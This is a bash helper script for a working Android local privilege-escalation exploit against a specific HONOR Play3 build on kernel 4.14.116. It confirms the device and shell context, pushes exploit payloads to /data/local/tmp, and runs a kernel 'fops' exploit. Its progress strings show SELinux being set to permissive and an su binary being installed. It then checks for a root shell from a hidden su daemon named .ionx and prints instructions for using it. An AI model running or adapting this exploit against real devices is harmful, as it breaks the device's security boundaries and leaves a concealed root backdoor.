# shellcheck shell=bash
# Shared helpers for run_usb.sh / run_termux.sh.
# The caller must set ROOT_DIR and may set FORCE=0/1.

PROGRESS_RE='(ks prepare|slide-sched-ok|stage fops-page|pselect returned|self-oom|root child (start|spawned|sid target|go|caps restored|installing su|su done|holding payload|result)|selinux-permissive|embedded su|perf-target\] (START|WATCH|ROOT|ROOT_READY|DAEMON)|pipe-physrw-summary|fresh-set validation failed|Kernel panic|BUG:|Oops|Killed|SIGKILL)'
EXPECTED_MODEL_PREFIX="ASK-AL00"
EXPECTED_KERNEL="4.14.116"
EXPECTED_FINGERPRINT="HONOR/ASK-AL00x/HWASK-H:10/HONORASK-AL00x/103.0.0.168C00:user/release-keys"

die() {
  echo "error: $*" >&2
  exit 1
}

adb_shell() {
  "${ADB_CMD[@]}" shell "$@"
}

guard_device() {
  local model fingerprint kernel uid existing
  model=$(adb_shell getprop ro.product.model 2>/dev/null | tr -d '\r')
  fingerprint=$(adb_shell getprop ro.build.fingerprint 2>/dev/null | tr -d '\r')
  kernel=$(adb_shell uname -r 2>/dev/null | tr -d '\r')
  uid=$(adb_shell id -u 2>/dev/null | tr -d '\r')
  echo "[device] model=$model kernel=$kernel"
  echo "[device] build=$fingerprint"
  echo "[device] adb shell uid=$uid"
  if [ "${FORCE:-0}" != 1 ]; then
    case "$model" in
      "$EXPECTED_MODEL_PREFIX"*) ;;
      *) die "model $model is not ASK-AL00x/HONOR Play3; use --force only for a matching device" ;;
    esac
    [ "$kernel" = "$EXPECTED_KERNEL" ] || die "kernel $kernel != $EXPECTED_KERNEL; use --force only if this build matches"
    [ "$fingerprint" = "$EXPECTED_FINGERPRINT" ] || die "untested build fingerprint; expected:
  $EXPECTED_FINGERPRINT
got:
  $fingerprint
The exploit offsets are build-specific; use --force only for the same kernel build."
    [ "$uid" = 2000 ] || die "adb shell uid=$uid, expected 2000 (shell); the exploit must run in the shell context"
  fi

  existing=$(adb_shell 'for f in /proc/[0-9]*/comm; do c=$(cat "$f" 2>/dev/null); case "$c" in ll_root_child|ionx) echo "$f $c";; esac; done' 2>/dev/null || true)
  if [ -n "$existing" ]; then
    echo "runtime root / su daemon already present:" >&2
    printf '%s\n' "$existing" >&2
    if [ "${FORCE:-0}" = 1 ]; then
      echo "warning: --force given; re-running the exploit with an existing payload holder is NOT recommended" >&2
    else
      die "reboot first (runtime root is lost on reboot). Do not kill ll_root_child; it holds the fops/SELinux payload."
    fi
  fi
}

push_payload() {
  local build_dir="$1"
  "${ADB_CMD[@]}" push "$build_dir/ionstack_preload.so" /data/local/tmp/ionstack_preload.so >/dev/null
  "${ADB_CMD[@]}" push "$build_dir/ionstack_perf_target" /data/local/tmp/ionstack_perf_target >/dev/null
  "${ADB_CMD[@]}" push "$ROOT_DIR/scripts/run_in_shell.sh" /data/local/tmp/run_in_shell.sh >/dev/null
  adb_shell 'chmod 755 /data/local/tmp/ionstack_preload.so /data/local/tmp/ionstack_perf_target /data/local/tmp/run_in_shell.sh'
}

run_and_check_root() {
  local log_prefix="$1"
  local mode="${2:-default}"
  local log_dir="$ROOT_DIR/logs"
  local log_file rc ok out i v env_prefix=""
  case "$mode" in
    default|fast) ;;
    *) die "invalid mode: $mode" ;;
  esac
  # Optional numeric tuning forwarded to the device shell, e.g.:
  #   IONSTACK_KS_REPEAT=64 IONSTACK_KS_AVERAGE=4 scripts/run_termux.sh
  for v in IONSTACK_KS_REPEAT IONSTACK_KS_AVERAGE IONSTACK_KS_CORRELATE_TOP \
           IONSTACK_KS_FAST_MATCH IONSTACK_KS_VALIDATE_SCAN_LIMIT \
           IONSTACK_KS_VALIDATE_COLLISIONS; do
    if [ -n "${!v:-}" ]; then
      case "${!v}" in
        *[!0-9]*) die "invalid numeric value for $v: ${!v}" ;;
      esac
      env_prefix+="$v=${!v} "
    fi
  done
  mkdir -p "$log_dir"
  log_file="$log_dir/${log_prefix}-$(date +%Y%m%d-%H%M%S).log"
  echo "[run] starting fops exploit (mode=$mode); full log: $log_file"
  set +e
  "${ADB_CMD[@]}" shell "${env_prefix}sh /data/local/tmp/run_in_shell.sh $mode" 2>&1 \
    | tee "$log_file" \
    | grep --line-buffered -E "$PROGRESS_RE" \
    | while IFS= read -r line; do printf '[%s] %s\n' "$(date +%H:%M:%S)" "$line"; done
  rc=${PIPESTATUS[0]}
  set -e
  echo "[run] command exit=$rc (target perf_event_open failure is expected; root is checked via the su daemon)"
  ok=0
  out=""
  for i in $(seq 1 15); do
    out=$(adb_shell '/data/local/tmp/.ionx -c "id"' 2>/dev/null | tr -d '\r' || true)
    if printf '%s\n' "$out" | grep -q 'uid=0(root)'; then
      ok=1
      break
    fi
    sleep 1
  done
  if [ "$ok" = 1 ]; then
    echo "[ok] root acquired"
    printf '%s\n' "$out"
    echo "root shell: adb shell, then /data/local/tmp/.ionx"
    echo "one-shot : adb shell '/data/local/tmp/.ionx -c \"id\"'"
    echo "keep ll_root_child and the ionx --daemon process alive; reboot clears the runtime root."
    return 0
  fi
  echo "[fail] root daemon not detected; full log: $log_file" >&2
  echo "hints: run from a clean boot (no previous runtime root); do not reuse an old IONSTACK_KASLR_BASE; inspect the log for landing/validation failures." >&2
  return 1
}
